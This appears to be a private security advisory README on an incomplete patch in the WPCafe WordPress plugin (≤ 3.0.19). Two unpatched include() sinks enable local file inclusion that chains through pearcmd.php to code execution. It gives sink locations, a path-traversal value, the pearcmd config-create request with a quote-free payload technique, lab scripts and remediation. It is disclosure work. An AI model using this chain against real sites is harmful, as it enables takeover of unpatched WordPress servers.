# WPCafe ≤ 3.0.19 — Incomplete Patch → LFI → RCE
### CVE-2026-75028 bypass (two unpatched sinks)

![Status](https://img.shields.io/badge/status-REPORTED-blue)
![Patch](https://img.shields.io/badge/patch-AWAITING%20PATCH-orange)
![Visibility](https://img.shields.io/badge/repo-PRIVATE-lightgrey)
![Severity](https://img.shields.io/badge/severity-CRITICAL%209.4-critical)

| | |
|---|---|
| **Researcher** | Mandip Guragai |
| **Discovery date** | October 11, 2026 |
| **Target** | WPCafe – Restaurant Menu, Online Food Ordering & Table Booking System (`wp-cafe`) |
| **Vendor** | Arraytics |
| **Affected versions** | **≤ 3.0.19** (latest at time of research) |
| **Vulnerability** | Incomplete patch (CVE-2026-75028 bypass) → Local File Inclusion → Remote Code Execution |
| **CVE reference** | CVE-2026-75028 (incomplete fix) |
| **Confirmed on** | WordPress **7.1.3** (fully patched core) |
| **Auth required** | **Contributor+** (with Elementor) |
| **Severity** | **Critical — CVSS 9.4** |
| **Status** | Reported · Awaiting vendor patch · Private disclosure |

> **This repository is private and contains security research only.** All testing
> was performed in an isolated local lab bound to `127.0.0.1`. No production
> systems were accessed. Payloads are bounded to passive markers; no webshell,
> reverse shell, or persistence is included.

---

## 1. Summary

The WPCafe 3.0.19 security release fixed only **one of three** vulnerable
`include()` sinks. **Two sinks remain exploitable in the latest version.**
Combined with `pearcmd.php` and `register_argc_argv=On` (present in the standard
`wordpress:php8.3-apache` image), this yields full **remote code execution on
WordPress 7.1.3 (fully patched core)**, executing as the web user `www-data`.

The WordPress-core hardening that mitigates the `pearcmd.php` LFI-to-RCE
primitive assumes the only reachable include is the core's own. Installing
WPCafe ≤ 3.0.19 reintroduces an attacker-controlled `include()`, so the **core
patch is bypassed through the plugin**.

### The three sinks

| Sink | Widget | Setting | Include site | 3.0.19 status |
|---|---|---|---|---|
| **A** | `wpc-menu` | `food_menu_style` | `core/shortcodes/views/food-menu/food-list.php:63` | ✅ **Patched** — strict `in_array()` allow-list (lines 49–50) |
| **B** | `wpc-location-menu` | `food_menu_style` | `core/shortcodes/views/food-menu/location-menu.php:28` | ❌ **Unpatched** — file byte-identical to 3.0.18 |
| **C** | `wpc-menu-tab` / `wpc-food-location` | `food_tab_menu_style` | `core/shortcodes/template-functions.php` (3.0.18 `:513`, 3.0.19 `:857`) | ❌ **Unpatched** — no allow-list in the tab render path |

The 3.0.19 allow-list exists only in `food-list.php`; Sinks B and C still pass an
attacker-controlled value into:

```php
include wpcafe()->plugin_directory . "/widgets/wpc-menus-list/style/{$style}.php";
```

## 2. Attack chain

```
        Contributor+ (can edit own post/draft)
                    │
                    │  sets style setting / renders Elementor widget
                    ▼
        ┌───────────────────────────────────────────────┐
        │  Elementor render_widget  /  page render       │
        └───────────────────────────────────────────────┘
             │                  │                  │
      ┌──────▼──────┐    ┌──────▼───────┐    ┌──────▼──────────┐
      │ Sink A      │    │ Sink B       │    │ Sink C          │
      │ wpc-menu    │    │ wpc-location │    │ wpc-menu-tab /  │
      │ (PATCHED)   │    │ -menu        │    │ wpc-food-location│
      │   ✗          │    │ (UNPATCHED)  │    │ (UNPATCHED)     │
      └─────────────┘    └──────┬───────┘    └──────┬──────────┘
                                │                   │
                                └─────────┬─────────┘
                                          ▼
                     include()  ──►  arbitrary local file read
                                          │
              ┌───────────────────────────┴───────────────────────────┐
              │ STAGE 1: point include at /usr/local/lib/php/pearcmd  │
              │          pass +config-create+… argv via query string  │
              │          PEAR writes /tmp/rce-marker.php              │
              └───────────────────────────┬───────────────────────────┘
                                          ▼
              ┌───────────────────────────────────────────────────────┐
              │ STAGE 2: include /tmp/rce-marker.php                  │
              │          embedded <?= … ?> executes                   │
              └───────────────────────────┬───────────────────────────┘
                                          ▼
                 RCE as www-data on WordPress 7.1.3 (patched core)
                 marker: WPCAFE-RCE-<uname>-www-data
```

## 3. Impact

- **Auth:** Contributor-level account + Elementor is sufficient (page render /
  `render_widget`).
- **Confidentiality:** arbitrary local file disclosure (config, secrets, `/tmp`).
- **Integrity/Availability:** remote code execution as `www-data` on hosts that
  ship `pearcmd.php` with `register_argc_argv=On` (standard PHP Apache image).
- **Core bypass:** exploitation succeeds against **fully patched WordPress 7.1.3**.

## 4. Proof of concept (local lab)

1. **LFI** — Sinks B/C with `food_*_style = ../../../../../../../tmp/wpc-canary`
   reflect `WPCAFE-LFI-CANARY` on **3.0.19** (Sinks B and C only; Sink A is fixed).
2. **Stage 1 (write)** — send argv through the query string while the sink
   includes `pearcmd`:

   ```
   GET /<page>/?+config-create+/<?=chr(87)…php_uname()…array_values(posix_getpwuid(posix_geteuid()))[0]?>+/tmp/rce-marker.php
   ```

3. **Stage 2 (exec)** — include `/tmp/rce-marker.php`; the embedded `<?= … ?>`
   runs and its output is reflected.

Observed marker:

```
WPCAFE-RCE-Linux <host> ... x86_64-www-data
```

> Implementation notes: a quote-bearing payload is neutralized by WordPress
> `wp_magic_quotes()` (`addslashes` on `$_SERVER['argv']`) together with PEAR's
> `preg_replace('!\\\\+!', '/')`; a quote-free, space-free `chr()` payload and a
> raw (un-encoded) request target are required.

## 5. Evidence

```
wpcafe-lab/evidence/
├── lfi-sink-a-3018.log        # 3.0.18 Sink A  -> FIRED
├── lfi-sink-a-3019.log        # 3.0.19 Sink A  -> NO-FIRE (patched)
├── lfi-sink-b-3018.log        # 3.0.18 Sink B  -> FIRED
├── lfi-sink-b-3019.log        # 3.0.19 Sink B  -> FIRED (unpatched)
├── lfi-sink-c-3018.log        # 3.0.18 Sink C  -> FIRED
├── lfi-sink-c-3019.log        # 3.0.19 Sink C  -> FIRED (unpatched)
├── lfi-control-style1-*.log   # negative controls (valid style) -> NO-FIRE
├── rce-stage1-write.log       # PEAR config-create write confirmed
├── rce-stage2-exec.log        # RCE marker in HTTP response
└── rce-result.txt             # full per-case verdicts
```

`rce-result.txt` (verbatim):

```
wp19 3.0.19 Sink B (wpc-location-menu) | stage1_file=yes | marker=WPCAFE-RCE-Linux …-www-data | VERDICT=FIRED
wp19 3.0.19 Sink C (wpc-menu-tab)      | stage1_file=yes | marker=WPCAFE-RCE-Linux …-www-data | VERDICT=FIRED
wp18 3.0.18 Sink A (wpc-menu)          | stage1_file=yes | marker=WPCAFE-RCE-Linux …-www-data | VERDICT=FIRED
```

Reproduce (local lab only):

```bash
cd wpcafe-lab
./up.sh          # WP 7.1.3 + WPCafe 3.0.18/3.0.19 + WooCommerce + Elementor + fixtures
./run-sinks.sh   # LFI: three sinks x two versions  -> evidence/lfi-sink-*.log
./run-rce.sh     # RCE chain (stage 1 + stage 2)    -> evidence/rce-*.log
```

## 6. Timeline

| Date | Event |
|---|---|
| **Oct 11, 2026** | Discovery and lab confirmation (LFI on Sinks B/C; LFI→RCE on WordPress 7.1.3) |
| **Oct 11, 2026** | Vendor **Arraytics** notified |
| **Oct 11, 2026** | CVE request submitted to **Wordfence** |
| *Pending* | Vendor patch |
| *Pending* | CVE assigned |
| *Pending* | Public disclosure |

## 7. Remediation

- Apply the strict style **allow-list to all include sinks**, not only
  `food-list.php` — specifically Sink B (`location-menu.php:28`) and Sink C
  (`core/shortcodes/template-functions.php` tab render).
- Never pass user-controlled data into an `include()` path; map style names to a
  fixed internal table.
- Defense in depth: `open_basedir`, disable `register_argc_argv`, and remove or
  restrict access to `pearcmd.php`.

## 8. Disclaimer

This repository is maintained for **authorized security research and defensive
purposes only**. All work was carried out in an isolated local lab bound to
`127.0.0.1`; no production or third-party systems were targeted. Demonstrations
are limited to passive markers and file disclosure. Do not use this material
against systems you are not explicitly authorized to test.

---

**Researcher:** Mandip Guragai · **Discovery:** October 11, 2026 · **Status:**
REPORTED · AWAITING PATCH · PRIVATE
